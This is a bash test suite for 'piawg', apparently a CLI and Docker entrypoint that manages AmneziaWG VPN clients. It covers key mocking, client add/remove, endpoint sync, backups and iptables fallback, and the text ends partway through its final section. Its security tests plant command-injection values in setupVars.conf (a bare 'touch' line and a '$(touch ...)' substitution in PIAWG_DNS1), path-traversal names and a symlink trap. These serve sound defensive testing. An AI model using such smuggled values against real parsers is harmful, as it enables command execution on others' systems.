#!/bin/bash
set -euo pipefail

ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
PIAWG_BIN="$ROOT_DIR/bin/piawg"
ENTRYPOINT_BIN="$ROOT_DIR/docker/entrypoint.sh"

TMP_ROOT="$(mktemp -d)"
trap 'rm -rf "$TMP_ROOT"' EXIT

TEST_DIR="$TMP_ROOT/amneziawg"
EXPORT_DIR="$TMP_ROOT/user-configs"

# Mock /usr/bin/awg
MOCK_AWG="$TMP_ROOT/mock_awg"
cat << 'EOF' > "$MOCK_AWG"
#!/bin/bash
case "${1:-}" in
  genkey)
    echo "MOCK_PRIV_KEY_$(date +%s%N)"
    ;;
  genpsk)
    echo "MOCK_PSK_KEY_$(date +%s%N)"
    ;;
  pubkey)
    read -r priv
    echo "MOCK_PUB_${priv#MOCK_PRIV_KEY_}"
    ;;
  syncconf)
    exit 0
    ;;
  show)
    printf 'SERVER_PRIV\tSERVER_PUB\t443\toff\n'
    printf 'CLIENT_PUB_1\t(none)\t1.2.3.4:51820\t10.8.1.2/32\t1700000000\t1024\t2048\t25\n'
    ;;
  *)
    echo "MOCK_UNEXPECTED:$*" >&2
    exit 1
    ;;
esac
EOF
chmod +x "$MOCK_AWG"

export REAL_AWG="$MOCK_AWG"
export PIAWG_NO_SUDO=1
export PIAWG_SKIP_SYNC=1

pass() { echo "[PASS] $1"; }
fail() { echo "[FAIL] $1" >&2; exit 1; }

# 1. Syntax checks
bash -n "$PIAWG_BIN" \
  && bash -n "$ENTRYPOINT_BIN" \
  && bash -n "$ROOT_DIR/completions/piawg" \
  && pass "bash -n syntax check (piawg CLI, docker entrypoint & completion)"

# 2. Missing PIAWG_HOST fails cleanly on add
EMPTY_HOST_DIR="$TMP_ROOT/no_host"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EMPTY_HOST_DIR" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
if PIAWG_DIR="$EMPTY_HOST_DIR" PIAWG_CONF="$EMPTY_HOST_DIR/awg0.conf" "$PIAWG_BIN" -a shouldfail -y &>/dev/null; then
  fail "add should fail when PIAWG_HOST is empty"
fi
pass "add requires PIAWG_HOST (no hardcoded personal endpoint)"

# 3. Docker entrypoint auto-init, input normalization, .env restart sync & idempotency
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_DIR="$TEST_DIR" \
PIAWG_SUBNET="10.9.0.0/24" \
PIAWG_HOST="https://nas.example.com:51820/" \
PIAWG_PORT="51820" \
PIAWG_DNS1="1.1.1.1" \
PIAWG_LAN_BYPASS="198.51.100.0/24, bad;cidr" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
[[ -f "$TEST_DIR/awg0.conf" && -f "$TEST_DIR/setupVars.conf" && -f "$TEST_DIR/keys/server_pub" ]] || fail "docker entrypoint did not initialize files"
grep -q "^Address = 10.9.0.1/24$" "$TEST_DIR/awg0.conf" || fail "docker entrypoint did not normalize /24 PIAWG_SUBNET"
grep -q 'PIAWG_HOST="nas.example.com"' "$TEST_DIR/setupVars.conf" || fail "docker entrypoint did not normalize URL/port in PIAWG_HOST"
grep -q "ListenPort = 51820" "$TEST_DIR/awg0.conf" || fail "docker entrypoint did not apply PIAWG_PORT"
grep -q "^MTU = 1280$" "$TEST_DIR/awg0.conf" || fail "docker entrypoint did not default MTU to 1280"
grep -q '^PIAWG_MTU="1280"$' "$TEST_DIR/setupVars.conf" || fail "docker entrypoint did not default PIAWG_MTU to 1280 in setupVars.conf"
grep -q "198.51.100.0/24 -j RETURN" "$TEST_DIR/awg0.conf" || fail "docker entrypoint did not apply valid PIAWG_LAN_BYPASS"
! grep -q "bad;cidr" "$TEST_DIR/awg0.conf" || fail "docker entrypoint injected invalid CIDR into awg0.conf"
[[ "$(grep -cE '^H[1-4] = [0-9]+-[0-9]+$' "$TEST_DIR/awg0.conf")" == "4" ]] || fail "docker entrypoint did not generate AWG 2.0 range syntax in H1-H4"
grep -qE '^I1 = <b 0x0001[0-9a-f]{4}2112a442><r 12><b 0x0026[0-9a-f]{4}><r (8|12|16|20|24|28|32)>$' "$TEST_DIR/awg0.conf" || fail "docker entrypoint did not generate RFC 5780 STUN I1"
orig_srv_pub=$(cat "$TEST_DIR/keys/server_pub")
orig_h1=$(awk -F' *= *' '/^H1 *=/{print $2; exit}' "$TEST_DIR/awg0.conf")

# Second run without env overrides preserves keys, H1-H4, and setupVars.conf
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$TEST_DIR" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
[[ "$(cat "$TEST_DIR/keys/server_pub")" == "$orig_srv_pub" ]] || fail "docker entrypoint overwrote existing server keys"
grep -q 'PIAWG_HOST="nas.example.com"' "$TEST_DIR/setupVars.conf" || fail "docker entrypoint lost existing PIAWG_HOST when env unset"

# Third run with explicit .env updates syncs ListenPort, MTU, and setupVars.conf while keeping keys & H1-H4 intact
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_DIR="$TEST_DIR" \
PIAWG_HOST="new-ddns.example.com" \
PIAWG_PORT="51821" \
PIAWG_MTU="1320" \
PIAWG_DNS1="9.9.9.9" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
[[ "$(cat "$TEST_DIR/keys/server_pub")" == "$orig_srv_pub" ]] || fail "docker entrypoint overwrote keys during .env sync"
[[ "$(awk -F' *= *' '/^H1 *=/{print $2; exit}' "$TEST_DIR/awg0.conf")" == "$orig_h1" ]] || fail "docker entrypoint overwrote H1 during .env sync"
grep -q "^ListenPort = 51821$" "$TEST_DIR/awg0.conf" || fail "docker entrypoint did not sync updated PIAWG_PORT to awg0.conf"
grep -q "^MTU = 1320$" "$TEST_DIR/awg0.conf" || fail "docker entrypoint did not sync updated PIAWG_MTU to awg0.conf"
grep -q 'PIAWG_HOST="new-ddns.example.com"' "$TEST_DIR/setupVars.conf" || fail "docker entrypoint did not sync updated PIAWG_HOST"
grep -q 'PIAWG_DNS1="9.9.9.9"' "$TEST_DIR/setupVars.conf" || fail "docker entrypoint did not sync updated PIAWG_DNS1"
pass "docker entrypoint auto-init, input normalization, .env live sync & idempotency"

export PIAWG_DIR="$TEST_DIR"

# 4. 0-client message on -l and -c
empty_l=$("$PIAWG_BIN" -l)
empty_c=$("$PIAWG_BIN" -c)
echo "$empty_l" | grep -q "There are no clients to list" || fail "0-client -l message mismatch"
echo "$empty_c" | grep -q "There are no clients to list" || fail "0-client -c message mismatch"
pass "0-client -l and -c match PiVPN message"

# 5. Add with default PSK, --no-psk, and IPv6 endpoint bracketing
sed -i "s|^PIAWG_EXPORT_DIR=.*|PIAWG_EXPORT_DIR=\"$EXPORT_DIR\"|" "$TEST_DIR/setupVars.conf"
"$PIAWG_BIN" -a alice -y >/dev/null
[[ -f "$TEST_DIR/configs/alice.conf" ]] || fail "alice.conf not created"
[[ -f "$TEST_DIR/keys/alice_priv" && -f "$TEST_DIR/keys/alice_pub" && -f "$TEST_DIR/keys/alice_psk" ]] || fail "alice keys/psk missing"
[[ -f "$EXPORT_DIR/alice.conf" ]] || fail "alice.conf not exported to PIAWG_EXPORT_DIR"
grep -q "Address = 10.9.0.2/32" "$TEST_DIR/configs/alice.conf" || fail "expected 10.9.0.2/32"
grep -q "MTU = 1320" "$TEST_DIR/configs/alice.conf" || fail "expected MTU 1320"
grep -q "Endpoint = new-ddns.example.com:51821" "$TEST_DIR/configs/alice.conf" || fail "endpoint mismatch"
grep -q "PresharedKey = MOCK_PSK_KEY_" "$TEST_DIR/configs/alice.conf" || fail "PSK missing from client conf"
grep -q "PresharedKey = MOCK_PSK_KEY_" "$TEST_DIR/awg0.conf" || fail "PSK missing from awg0.conf"

"$PIAWG_BIN" -a bob --no-psk -y >/dev/null
[[ ! -f "$TEST_DIR/keys/bob_psk" ]] || fail "bob_psk should not exist with --no-psk"
! grep -q "PresharedKey" "$TEST_DIR/configs/bob.conf" || fail "PresharedKey should not be in bob.conf"
grep -q "Address = 10.9.0.3/32" "$TEST_DIR/configs/bob.conf" || fail "expected bob to get 10.9.0.3/32"

sed -i 's|^PIAWG_HOST=.*|PIAWG_HOST="2001:db8::1"|' "$TEST_DIR/setupVars.conf"
"$PIAWG_BIN" -a v6client -y >/dev/null
grep -q 'Endpoint = \[2001:db8::1\]:51821' "$TEST_DIR/configs/v6client.conf" || fail "IPv6 endpoint not bracketed"
sed -i 's|^PIAWG_HOST=.*|PIAWG_HOST="new-ddns.example.com"|' "$TEST_DIR/setupVars.conf"
pass "add creates PSK / --no-psk / export copy / IPv6 bracketed endpoint"

# 6. List (-l) and Show (-s) with name, direct index, and multi-client
list_out=$("$PIAWG_BIN" -l)
echo "$list_out" | grep -q "alice" && echo "$list_out" | grep -q "bob" || fail "list missing clients"
show_out=$("$PIAWG_BIN" -s alice)
echo "$show_out" | grep -q "Address = 10.9.0.2/32" || fail "piawg -s alice failed"
show_idx=$("$PIAWG_BIN" -s 1)
echo "$show_idx" | grep -q "Address = 10.9.0.2/32" || fail "piawg -s 1 failed"
show_multi=$("$PIAWG_BIN" -s alice bob)
echo "$show_multi" | grep -q "Address = 10.9.0.2/32" && echo "$show_multi" | grep -q "Address = 10.9.0.3/32" || fail "piawg -s alice bob failed"
pass "list (-l) and show (-s) support name, direct index, and multi-client"

# 7. Sync server Endpoint, MTU & obfuscation params (-sync): preserves backslashes in I1 and original mtime
touch -d "2025-01-02 03:04:05" "$TEST_DIR/configs/alice.conf"
orig_mtime=$(stat -c '%Y' "$TEST_DIR/configs/alice.conf")
sed -i 's/^MTU = 1320$/MTU = 1340/' "$TEST_DIR/awg0.conf"
sed -i 's/^I1 = .*/I1 = <b 0x01><t \\n\\t>/' "$TEST_DIR/awg0.conf"
"$PIAWG_BIN" -sync --dry-run >/dev/null
grep -q "MTU = 1320" "$TEST_DIR/configs/alice.conf" || fail "-sync --dry-run modified alice.conf"
"$PIAWG_BIN" -sync >/dev/null
grep -q "MTU = 1340" "$TEST_DIR/configs/alice.conf" || fail "-sync did not update MTU in alice.conf"
grep -Fq 'I1 = <b 0x01><t \n\t>' "$TEST_DIR/configs/alice.conf" || fail "-sync mangled backslashes in I1"
[[ "$(stat -c '%Y' "$TEST_DIR/configs/alice.conf")" == "$orig_mtime" ]] || fail "-sync overwrote alice.conf mtime"
grep -q "MTU = 1340" "$EXPORT_DIR/alice.conf" || fail "-sync did not update exported alice.conf"
pass "-sync updates MTU & obfs params (preserving backslashes, mtime, keys, PSK)"

# 8. Off / On toggle (multi-client, -v disabled list, multi-index snapshot, empty disabled prompt)
"$PIAWG_BIN" -off alice bob -y >/dev/null
grep -q '^#\[disabled\] ### begin alice ###$' "$TEST_DIR/awg0.conf" || fail "alice not disabled"
grep -q '^#\[disabled\] ### begin bob ###$' "$TEST_DIR/awg0.conf" || fail "bob not disabled"
off_v=$("$PIAWG_BIN" -off -v)
echo "$off_v" | grep -q "alice" && echo "$off_v" | grep -q "bob" || fail "piawg -off -v missing disabled clients"
"$PIAWG_BIN" -on 1 2 -y >/dev/null
grep -q '^### begin alice ###$' "$TEST_DIR/awg0.conf" || fail "alice not re-enabled via index"
grep -q '^### begin bob ###$' "$TEST_DIR/awg0.conf" || fail "bob not re-enabled via multi-index"
no_dis_out=$("$PIAWG_BIN" -on)
echo "$no_dis_out" | grep -q "No disabled clients found" || fail "piawg -on with 0 disabled clients gave wrong message"
pass "off/on supports multi-client, -v, multi-index snapshot, and empty-list prompt"

# 9. Remove cleans configs/, keys/, PSK, export dir, and reuses freed IP
printf '\n' | "$PIAWG_BIN" -r alice >/dev/null
[[ -f "$TEST_DIR/configs/alice.conf" ]] || fail "remove did not default to No"
"$PIAWG_BIN" -r alice -y >/dev/null
[[ ! -f "$TEST_DIR/configs/alice.conf" && ! -f "$TEST_DIR/keys/alice_psk" && ! -f "$EXPORT_DIR/alice.conf" ]] || fail "alice files not fully removed"
"$PIAWG_BIN" -a charlie -y >/dev/null
grep -q "Address = 10.9.0.2/32" "$TEST_DIR/configs/charlie.conf" || fail "did not reuse freed gap IP 10.9.0.2"
pass "remove cleans configs/keys/PSK/export and reuses freed IP"

# 10. Connected clients (-c / -c -b / -c -h) & edge-case validation
conn_bytes=$("$PIAWG_BIN" -c -b)
echo "$conn_bytes" | grep -q "1024" && echo "$conn_bytes" | grep -q "2048" || fail "piawg -c -b did not show raw bytes"
"$PIAWG_BIN" -c -h | grep -q "Usage: piawg <-c|clients>" || fail "piawg -c -h did not print usage"
if "$PIAWG_BIN" show_unknown &>/dev/null; then fail "piawg accepted unknown command"; fi
for bad in "../bad" "server" "123" "-leadingdash" "bad.dot"; do
  if "$PIAWG_BIN" -a "$bad" -y &>/dev/null; then fail "add accepted forbidden name: $bad"; fi
done
missing_n_out=$("$PIAWG_BIN" -a -n 2>&1 || true)
echo "$missing_n_out" | grep -q "Missing value" || fail "piawg -a -n did not report missing value"
if "$PIAWG_BIN" -a --unknown-flag &>/dev/null; then fail "piawg -a accepted unknown flag"; fi
"$PIAWG_BIN" -qr -h | grep -q "\-a256" || fail "piawg -qr -h missing -a256"
pass "connected clients (-c) and edge-case argument validation"

# 11. Docker persistent backup (-bk), CLI path rejection, non-recursive archiving & symlink protection
if "$PIAWG_BIN" -bk /etc &>/dev/null; then fail "piawg -bk should reject arbitrary CLI path"; fi
PIAWG_TEST_DOCKER=1 "$PIAWG_BIN" -bk >/dev/null
sleep 1
PIAWG_TEST_DOCKER=1 "$PIAWG_BIN" -bk >/dev/null
latest_bk=$(find "$TEST_DIR/backups" -name 'piawg-backup-*.tgz' | sort | tail -n1)
[[ -n "$latest_bk" && -f "$latest_bk" ]] || fail "docker backup not saved to persistent backups/ subdir"
[[ "$(stat -c '%a' "$latest_bk")" == "600" ]] || fail "backup archive permissions not 600"
tar -tzf "$latest_bk" | grep -q "amneziawg/awg0.conf" || fail "backup missing awg0.conf"
! tar -tzf "$latest_bk" | grep -q "backups/piawg-backup-" || fail "docker backup recursively archived previous backups!"

echo "DO_NOT_OVERWRITE" > "$TMP_ROOT/sensitive.txt"
ln -s "$TMP_ROOT/sensitive.txt" "$EXPORT_DIR/symlinktest.conf"
"$PIAWG_BIN" -a symlinktest -y >/dev/null
[[ "$(cat "$TMP_ROOT/sensitive.txt")" == "DO_NOT_OVERWRITE" ]] || fail "symlink in EXPORT_DIR overwrote target file!"
ln -s "$TEST_DIR/backups" "$TMP_ROOT/symlink_backup_dir"
sed -i "s|^PIAWG_BACKUP_DIR=.*|PIAWG_BACKUP_DIR=\"$TMP_ROOT/symlink_backup_dir\"|" "$TEST_DIR/setupVars.conf"
if "$PIAWG_BIN" -bk &>/dev/null; then
  fail "piawg -bk should refuse symlinked backup directory"
fi
sed -i "s|^PIAWG_BACKUP_DIR=.*|PIAWG_BACKUP_DIR=\"$TEST_DIR/backups\"|" "$TEST_DIR/setupVars.conf"
pass "docker persistent backups (non-recursive) and symlink protection"

# 12. Offline interface resilience, flock concurrency lock & iptables-legacy fallback
offline_out=$(PIAWG_SKIP_SYNC=0 PIAWG_IFACE="awg99" PIAWG_CONF="$TEST_DIR/awg0.conf" "$PIAWG_BIN" -a offlinetest -y)
echo "$offline_out" | grep -q "currently down; config saved" || fail "offline add did not print graceful offline notice"

if command -v flock &>/dev/null; then
  lock_err=$(flock -x "$TEST_DIR/.piawg.lock" -c "PIAWG_LOCK_TIMEOUT=1 '$PIAWG_BIN' -a lockvictim -y" 2>&1 || true)
  echo "$lock_err" | grep -q "lock timeout" || fail "flock contention did not report lock timeout: $lock_err"
fi

MOCK_BIN_DIR="$TMP_ROOT/mock_iptables_bin"
mkdir -p "$MOCK_BIN_DIR"
printf '#!/bin/bash\nexit 1\n' > "$MOCK_BIN_DIR/iptables"
printf '#!/bin/bash\nexit 0\n' > "$MOCK_BIN_DIR/iptables-legacy"
printf '#!/bin/bash\necho "$@" >> "%s/ua.log"\n' "$TMP_ROOT" > "$MOCK_BIN_DIR/update-alternatives"
chmod +x "$MOCK_BIN_DIR/iptables" "$MOCK_BIN_DIR/iptables-legacy" "$MOCK_BIN_DIR/update-alternatives"
PATH="$MOCK_BIN_DIR:$PATH" \
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_TEST_IPTABLES_FALLBACK=1 \
PIAWG_DIR="$TEST_DIR" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
grep -q -- "--set iptables /usr/sbin/iptables-legacy" "$TMP_ROOT/ua.log" || fail "entrypoint did not fall back to iptables-legacy on nf_tables failure"

# Also verify automatic switch when iptables-nft succeeds (rc=0) but warns that iptables-legacy tables are present (e.g. Unraid br0)
rm -f "$TMP_ROOT/ua.log"
printf '#!/bin/bash\necho "# Warning: iptables-legacy tables present, use iptables-legacy to see them" >&2\nexit 0\n' > "$MOCK_BIN_DIR/iptables"
chmod +x "$MOCK_BIN_DIR/iptables"
PATH="$MOCK_BIN_DIR:$PATH" PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_IPTABLES_FALLBACK=1 PIAWG_DIR="$TEST_DIR" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
grep -q -- "--set iptables /usr/sbin/iptables-legacy" "$TMP_ROOT/ua.log" || fail "entrypoint did not switch to iptables-legacy when legacy tables are present"

# Verify pure nf_tables (rc=0, no warning) stays on iptables-nft
rm -f "$TMP_ROOT/ua.log"
printf '#!/bin/bash\nexit 0\n' > "$MOCK_BIN_DIR/iptables"
chmod +x "$MOCK_BIN_DIR/iptables"
PATH="$MOCK_BIN_DIR:$PATH" PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_IPTABLES_FALLBACK=1 PIAWG_DIR="$TEST_DIR" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
[[ ! -f "$TMP_ROOT/ua.log" ]] || fail "entrypoint unexpectedly switched to iptables-legacy on pure nf_tables"
pass "offline interface handling, flock lock, and automatic iptables-legacy fallback (no-nft & br0 coexistence)"

# 13. Security hardening: setupVars.conf shell-injection immunity & PIAWG_IFACE validation
INJ_DIR="$TMP_ROOT/sec_inject"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$INJ_DIR" PIAWG_HOST="vpn.example.com" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
cat << EOF >> "$INJ_DIR/setupVars.conf"
touch "$TMP_ROOT/pwned_bare_cmd"
PIAWG_DNS1="1.1.1.1\$(touch $TMP_ROOT/pwned_cmd_sub)"
EOF
PIAWG_DIR="$INJ_DIR" "$PIAWG_BIN" -l >/dev/null
if PIAWG_DIR="$INJ_DIR" "$PIAWG_BIN" -a injclient -y &>/dev/null; then
  fail "piawg -a accepted malformed PIAWG_DNS1 containing shell metacharacters"
fi
[[ ! -e "$TMP_ROOT/pwned_bare_cmd" && ! -e "$TMP_ROOT/pwned_cmd_sub" ]] || fail "CRITICAL: setupVars.conf executed shell commands!"

for bad_iface in "../evil" "-flag" "bad/iface" "too_long_interface_name_99"; do
  if PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$TMP_ROOT/badif" PIAWG_IFACE="$bad_iface" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" &>/dev/null; then
    fail "entrypoint accepted invalid PIAWG_IFACE: $bad_iface"
  fi
  if PIAWG_DIR="$TEST_DIR" PIAWG_IFACE="$bad_iface" "$PIAWG_BIN" -l &>/dev/null; then
    fail "piawg accepted invalid PIAWG_IFACE: $bad_iface"
  fi
done
pass "security hardening: setupVars.conf non-executing parser & PIAWG_IFACE validation"

# 14. Boolean PIAWG_USE_PSK=true/false, conntrack + dynamic egress NIC sync, subnet warning & qrencode error check
BOOL_DIR="$TMP_ROOT/bool_test"
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_DIR="$BOOL_DIR" \
PIAWG_EGRESS_DEV="eth0" \
PIAWG_HOST="vpn.example.com" \
PIAWG_USE_PSK="true" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
grep -q -- "-m conntrack --ctstate RELATED,ESTABLISHED" "$BOOL_DIR/awg0.conf" || fail "awg0.conf missing -m conntrack rule"
grep -q -- "-o eth0 -j MASQUERADE" "$BOOL_DIR/awg0.conf" || fail "awg0.conf missing initial eth0 egress"
PIAWG_DIR="$BOOL_DIR" "$PIAWG_BIN" -a boolpsk -y >/dev/null
grep -q "PresharedKey = MOCK_PSK_KEY_" "$BOOL_DIR/configs/boolpsk.conf" || fail "PIAWG_USE_PSK=true did not enable PSK!"

# Restart with changed egress NIC (eno1) and changed PIAWG_SUBNET -> updates NIC and logs subnet warning
restart_out=$(
  PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$BOOL_DIR" \
  PIAWG_EGRESS_DEV="eno1" \
  PIAWG_SUBNET="10.77.0" \
  REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN"
)
grep -q -- "-o eno1 -j MASQUERADE" "$BOOL_DIR/awg0.conf" || fail "entrypoint did not update egress NIC to eno1"
echo "$restart_out" | grep -q "WARNING: PIAWG_SUBNET" || fail "entrypoint did not warn on PIAWG_SUBNET mismatch"

if PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$TMP_ROOT/badka" PIAWG_KEEPALIVE="25s" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" &>/dev/null; then
  fail "entrypoint accepted invalid PIAWG_KEEPALIVE=25s"
fi

MOCK_QR_DIR="$TMP_ROOT/mock_qr_bin"
mkdir -p "$MOCK_QR_DIR"
printf '#!/bin/bash\necho "qr encode error" >&2\nexit 1\n' > "$MOCK_QR_DIR/qrencode"
chmod +x "$MOCK_QR_DIR/qrencode"
if PATH="$MOCK_QR_DIR:$PATH" PIAWG_DIR="$BOOL_DIR" "$PIAWG_BIN" -qr boolpsk &>/dev/null; then
  fail "piawg -qr succeeded despite qrencode failure"
fi

# Verify PPPoE / point-to-point default route without 'via' (e.g. 'default dev ppp0 scope link') parses 'ppp0'
MOCK_IP_DIR="$TMP_ROOT/mock_ip_bin"
mkdir -p "$MOCK_IP_DIR"
printf '#!/bin/bash\necho "default dev ppp0 scope link"\n' > "$MOCK_IP_DIR/ip"
chmod +x "$MOCK_IP_DIR/ip"
PPPOE_DIR="$TMP_ROOT/pppoe_test"
PATH="$MOCK_IP_DIR:$PATH" \
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_DIR="$PPPOE_DIR" \
PIAWG_HOST="vpn.example.com" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
grep -q -- "-o ppp0 -j MASQUERADE" "$PPPOE_DIR/awg0.conf" || fail "entrypoint failed to parse 'dev ppp0' from via-less default route"
pass "boolean PIAWG_USE_PSK, dynamic/PPPoE egress NIC sync, conntrack rules & qrencode error check"

# 15. Parsing hardening: tabs/inline comments, octet <= 255, awg0.conf Address precedence, missing MTU insert, reordered -o egress
PARSE_DIR="$TMP_ROOT/parse_hardening"
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_EGRESS_DEV="eth0" \
PIAWG_DIR="$PARSE_DIR" \
PIAWG_HOST="vpn.example.com" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null

# Reject out-of-range IPv4 octets in PIAWG_SUBNET
if PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$TMP_ROOT/badsub" PIAWG_SUBNET="300.1.1" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" &>/dev/null; then
  fail "entrypoint accepted out-of-range PIAWG_SUBNET=300.1.1"
fi

# Tab + inline comment on ListenPort, hand-edited Address subnet, missing MTU, reordered -o flag
sed -i 's/^ListenPort = 443$/ListenPort\t=\t51822   # custom port/' "$PARSE_DIR/awg0.conf"
sed -i 's|^Address = 10.8.1.1/24$|Address = 10.50.0.1/24 # custom subnet|' "$PARSE_DIR/awg0.conf"
sed -i '/^MTU = /d' "$PARSE_DIR/awg0.conf"
sed -i 's|-o eth0 -j MASQUERADE|-j MASQUERADE   -o   eth0|' "$PARSE_DIR/awg0.conf"

# Restart with PIAWG_MTU=1360 & new egress ens18 -> inserts missing MTU and swaps reordered -o eth0 -> ens18
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_EGRESS_DEV="ens18" \
PIAWG_MTU="1360" \
PIAWG_DIR="$PARSE_DIR" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
grep -q "^MTU = 1360$" "$PARSE_DIR/awg0.conf" || fail "entrypoint did not insert missing MTU into existing awg0.conf"
grep -q -- "-o ens18" "$PARSE_DIR/awg0.conf" || fail "entrypoint did not update reordered -o eth0 to ens18"

# piawg -a must parse clean port 51822 (no tab/comment) and follow awg0.conf subnet 10.50.0
PIAWG_DIR="$PARSE_DIR" "$PIAWG_BIN" -a parseclient -y >/dev/null
grep -q "^Endpoint = vpn.example.com:51822$" "$PARSE_DIR/configs/parseclient.conf" || fail "piawg -a failed to strip tab/comment from ListenPort"
grep -q "^Address = 10.50.0.2/32$" "$PARSE_DIR/configs/parseclient.conf" || fail "piawg -a did not follow awg0.conf Address subnet 10.50.0"
grep -q "^MTU = 1360$" "$PARSE_DIR/configs/parseclient.conf" || fail "piawg -a did not pick up inserted MTU 1360"
pass "parsing hardening: tabs/comments, subnet <=255, awg0.conf Address precedence, missing MTU insert & reordered -o"

# 16. Optional PIAWG_ENDPOINT_PORT override (whitespace/leading-zero safe, piawg -d display, entrypoint Endpoint change notice & piawg -sync)
EP_DIR="$TMP_ROOT/ep_port_test"
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_EGRESS_DEV="eth0" \
PIAWG_DIR="$EP_DIR" \
PIAWG_HOST="vpn.example.com" \
PIAWG_PORT=" 443 " \
PIAWG_ENDPOINT_PORT=" 051820 " \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
grep -q "^ListenPort = 443$" "$EP_DIR/awg0.conf" || fail "PIAWG_ENDPOINT_PORT altered server ListenPort"
PIAWG_DIR="$EP_DIR" "$PIAWG_BIN" -a unraidclient -y >/dev/null
grep -q "^Endpoint = vpn.example.com:51820$" "$EP_DIR/configs/unraidclient.conf" || fail "piawg -a did not trim/normalize PIAWG_ENDPOINT_PORT=51820"
dbg_ep_out=$(PIAWG_DIR="$EP_DIR" "$PIAWG_BIN" -d 2>&1 || true)
echo "$dbg_ep_out" | grep -q "Client Endpoint: vpn.example.com:51820 (mapped -> container UDP 443)" || fail "piawg -d did not display mapped Client Endpoint"

# Re-running with identical Endpoint should NOT emit Endpoint change warning
no_chg_log=$(PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" PIAWG_ENDPOINT_PORT="51820" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN")
! echo "$no_chg_log" | grep -q "Updated Client Endpoint:" || fail "entrypoint falsely warned when Endpoint did not change"

# Clearing PIAWG_ENDPOINT_PORT="   " (blank spaces) emits piawg -sync notice (51820 -> 443) and outdated-client notice persists across restarts until piawg -sync is run
clr_log=$(PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_DIR="$EP_DIR" \
PIAWG_ENDPOINT_PORT="   " \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN")
echo "$clr_log" | grep -q "^\[piawg-docker\] Updated Client Endpoint: vpn.example.com:51820 -> vpn.example.com:443$" || fail "entrypoint did not log clean Client Endpoint change"
echo "$clr_log" | grep -q "NOTICE: 1 client config(s) outdated (Endpoint) — run 'piawg -sync' to update." || fail "entrypoint did not detect outdated client Endpoint specifically"

# Even on a subsequent restart with no env change, outdated client notice still shows until piawg -sync is run
second_log=$(PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP_DIR" PIAWG_ENDPOINT_PORT="" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN")
echo "$second_log" | grep -q "NOTICE: 1 client config(s) outdated (Endpoint) — run 'piawg -sync' to update." || fail "outdated client notice disappeared before running piawg -sync"

PIAWG_DIR="$EP_DIR" "$PIAWG_BIN" -sync >/dev/null
grep -q "^Endpoint = vpn.example.com:443$" "$EP_DIR/configs/unraidclient.conf" || fail "piawg -sync did not sync updated Endpoint port to existing client"

# After piawg -sync, restarting emits NO outdated client warning
clean_log=$(PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP_DIR" PIAWG_ENDPOINT_PORT="" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN")
! echo "$clean_log" | grep -q "client config(s) outdated" || fail "outdated client notice remained after running piawg -sync"

# Mutating server obfuscation with leading spaces + inline comment triggers precise (Obfuscation) notice, and piawg -sync clears it cleanly (ignoring unregistered stray .conf files)
sed -i 's/^S3 = .*/  S3 = 32 # custom padding/' "$EP_DIR/awg0.conf"
printf '[Interface]\nMTU = 1200\n[Peer]\nEndpoint = stale.example.com:9999\n' > "$EP_DIR/configs/unregistered_copy.conf"
obfs_log=$(PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP_DIR" PIAWG_ENDPOINT_PORT="" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN")
echo "$obfs_log" | grep -q "NOTICE: 1 client config(s) outdated (Obfuscation) — run 'piawg -sync' to update." || fail "entrypoint did not detect indented outdated Obfuscation or counted unregistered conf"
